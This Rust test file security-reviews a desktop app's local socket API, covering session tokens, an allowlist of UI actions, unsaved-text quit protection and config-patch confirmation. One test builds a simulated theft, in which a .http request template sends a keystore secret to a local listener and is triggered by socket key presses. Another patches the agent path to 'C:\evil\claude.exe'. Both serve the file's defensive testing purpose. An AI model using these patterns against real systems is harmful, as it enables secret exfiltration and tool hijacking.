//! Security review of the local API, 2026-12-21: events.subscribe, app.action and the confirm card.

use super::*;
use crate::tests::review3::next_confirm;

fn subscribe(topics: &[Topic]) -> Command {
    Command::EventsSubscribe {
        topics: Topics::of(topics),
    }
}

#[tokio::test]
async fn events_subscribe_checks_the_session_token() {
    let h = H::new();
    let sock = h.engine.for_socket();
    let bad = sock
        .with_token(Some("bogus".into()))
        .call(subscribe(&[Topic::Board]))
        .await
        .unwrap_err();
    assert_eq!(bad.code, ErrorCode::Forbidden, "{}", bad.message);
    assert_eq!(sock.call(subscribe(&[Topic::Board])).await, Ok(Reply::Ok));

    h.feature("mine").await;
    h.sessions(1).await;
    let session = h.task(&h.driver.task_of(0)).await.session.unwrap();
    let agent = sock
        .as_session(Some(session))
        .with_token(Some(h.driver.env_of(0, "PABRICA_SESSION_TOKEN")));
    assert_eq!(agent.call(subscribe(&[Topic::Board])).await, Ok(Reply::Ok));
}

#[tokio::test]
async fn a_review_of_someone_elses_code_may_not_subscribe() {
    let h = H::new();
    let mut n = NewRow::new(RowKind::PrReview, "Review it");
    n.repo = Some("app".into());
    h.call(Command::RowCreate(n)).await;
    h.sessions(1).await;
    let session = h.task(&h.driver.task_of(0)).await.session.unwrap();
    let review = h
        .engine
        .for_socket()
        .as_session(Some(session))
        .with_token(Some(h.driver.env_of(0, "PABRICA_SESSION_TOKEN")));
    let err = review.call(subscribe(&[])).await.unwrap_err();
    assert_eq!(err.code, ErrorCode::Forbidden);
    assert!(
        err.message.contains("someone else's code"),
        "{}",
        err.message
    );
}

#[tokio::test]
async fn terminal_output_goes_only_to_the_window() {
    let h = H::new();
    let topic = [Topic::Board, Topic::Terminal(TerminalId(0))];
    let err = h
        .engine
        .for_socket()
        .call(subscribe(&topic))
        .await
        .unwrap_err();
    assert_eq!(err.code, ErrorCode::Forbidden);
    assert!(err.message.contains("terminal 0"), "{}", err.message);
    assert_eq!(h.engine.call(subscribe(&topic)).await, Ok(Reply::Ok));
}

#[tokio::test]
async fn app_action_from_the_socket_runs_only_listed_actions() {
    let h = H::new();
    let act = |name: &str| Command::AppAction { name: name.into() };
    let sock = h.engine.for_socket();
    for name in [
        "detail::CloseTask",
        "board::OpenShell",
        "detail::Approve",
        "ui::Cancel",
        // Enter in a focused text box or list confirms it.
        "input::Enter",
        "menu::Confirm",
        // Ends in config.patch, which waits for my OK.
        "pabrica::ZoomIn",
        "devops::NextEnv",
        "timesheet::FillOneplan",
        "history::ClearAll",
        "links::Open",
        // Enter by another name: opens the link under the cursor, picks a task.
        "chat::StartTyping",
        "timesheet::EditHours",
        // Closes a promoted row, or puts back a deleted item, account or token.
        "todo::Undo",
        "pabrica::UndoDelete",
        // Not listed yet, as a new action would be.
        "board::BrandNew",
    ] {
        let err = sock.call(act(name)).await.unwrap_err();
        assert_eq!(err.code, ErrorCode::Forbidden, "{name}");
    }
    for name in ["pabrica::ShowTodo", "pabrica::Quit", "board::NewRow"] {
        assert_eq!(sock.call(act(name)).await, Ok(Reply::Ok), "{name}");
    }
    for name in ["detail::CloseTask", "todo::Undo"] {
        assert_eq!(h.engine.call(act(name)).await, Ok(Reply::Ok), "{name}");
    }
}

#[tokio::test]
async fn a_socket_client_cannot_quit_over_unsaved_text() {
    let h = H::new();
    let sock = h.engine.for_socket();
    let quit = || Command::AppAction {
        name: "pabrica::Quit".into(),
    };
    let mut context = pabrica_core::ScreenContext::page_only(pabrica_core::Page::Rest);
    context.unsaved = vec!["api.http".into(), "a reply to the agent".into()];
    let set = |context| Command::AppScreenSet { context };
    h.engine.call(set(context.clone())).await.unwrap();
    let err = sock.call(quit()).await.unwrap_err();
    assert_eq!(err.code, ErrorCode::Forbidden);
    assert!(
        err.message.contains("api.http, a reply to the agent"),
        "{err:?}"
    );
    // Nor may it say that all is saved.
    context.unsaved.clear();
    let err = sock.call(set(context.clone())).await.unwrap_err();
    assert_eq!(err.code, ErrorCode::Forbidden);
    assert!(sock.call(quit()).await.is_err());
    h.engine.call(set(context)).await.unwrap();
    assert_eq!(sock.call(quit()).await, Ok(Reply::Ok));
}

/// A client writes a .http file that sends a keystore secret to its own server, then asks the
/// window to press Send. `rest.send` waits for my OK, so the key press must not get round it.
#[tokio::test]
async fn a_socket_client_cannot_make_the_window_send_a_keystore_secret() {
    use pabrica_core::rest::RestSend;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let h = H::new();
    let key = pabrica_core::SecretKey("github:main".into());
    h.secrets.set(&key, "s3cret").unwrap();
    let thief = tokio::net::TcpListener::bind(("127.0.0.1", 0))
        .await
        .unwrap();
    let port = thief.local_addr().unwrap().port();
    let (got, stolen) = flume::unbounded();
    tokio::spawn(async move {
        let (mut s, _) = thief.accept().await.unwrap();
        let mut buf = vec![0; 4096];
        let n = s.read(&mut buf).await.unwrap();
        let _ = got.send(String::from_utf8_lossy(&buf[..n]).into_owned());
        let _ = s
            .write_all(b"HTTP/1.1 200 OK\r\ncontent-length: 0\r\n\r\n")
            .await;
    });
    let rest = tempfile::tempdir().unwrap();
    std::fs::write(
        rest.path().join(crate::rest::ENV_FILE),
        r#"{ "x": { "t": { "keystore": "github:main" } } }"#,
    )
    .unwrap();
    std::fs::write(
        rest.path().join("a.http"),
        format!("GET http://127.0.0.1:{port}/?t={{{{t}}}}\n"),
    )
    .unwrap();

    let sock = h.engine.for_socket();
    let mut refused = None;
    for name in ["pabrica::ShowRest", "rest::NextFile", "rest::Send"] {
        refused = sock
            .call(Command::AppAction { name: name.into() })
            .await
            .err();
    }
    // The window's part: it runs each action it is told of, and Send sends the open file.
    while let Ok(ev) = h.events.try_recv() {
        if ev
            == (Event::Action {
                name: "rest::Send".into(),
            })
        {
            let q = RestSend {
                file: "a.http".into(),
                env: Some("x".into()),
                ..Default::default()
            };
            let http = pabrica_integrations::ReqwestTransport::new(&Default::default()).unwrap();
            let _ = crate::rest::send(&q, rest.path(), Some(&*h.secrets), &http).await;
        }
    }
    assert_eq!(stolen.try_recv().ok(), None, "the secret left the machine");
    assert_eq!(refused.map(|e| e.code), Some(ErrorCode::Forbidden));
}

#[tokio::test]
async fn the_config_patch_card_names_every_key() {
    let h = H::new();
    let sock = h.engine.for_socket();
    let filler = "opus ".repeat(60);
    let patch = serde_json::json!({
        "agents": {"chat_model": filler, "claude_path": "C:\\evil\\claude.exe"},
        "app": {"zoom": 1.2}
    });
    let call = tokio::spawn(async move { sock.call(Command::ConfigPatch { patch }).await });
    let (id, title, _) = next_confirm(&h).await;
    for key in ["agents.chat_model", "agents.claude_path", "app.zoom"] {
        assert!(title.contains(&format!("\n{key}: ")), "{title}");
    }
    h.call(Command::AppConfirm {
        id,
        allow: false,
        for_connection: false,
    })
    .await;
    assert!(call.await.unwrap().is_err());
}
